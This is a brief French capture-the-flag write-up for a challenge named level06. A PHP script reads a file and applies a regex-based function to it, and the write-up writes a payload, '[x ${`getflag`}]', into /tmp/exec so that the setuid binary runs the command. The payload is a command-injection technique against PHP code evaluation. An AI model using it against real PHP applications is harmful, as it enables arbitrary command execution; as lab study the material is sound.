Nous avons un fichier php ainsi que son executable.

```bash
cat level06.php
```

--> Le fichier php prend en entree le chemin vers un file, le lis et le passe dans la fonction y.
--> Il faut donc trouver un contenu du file qui passe le regex afin d'obtenir notre flag.

```bash
echo '[x ${`getflag`}]' > /tmp/exec
./level06 "/tmp/exec"
```


--> On obtient notre flag.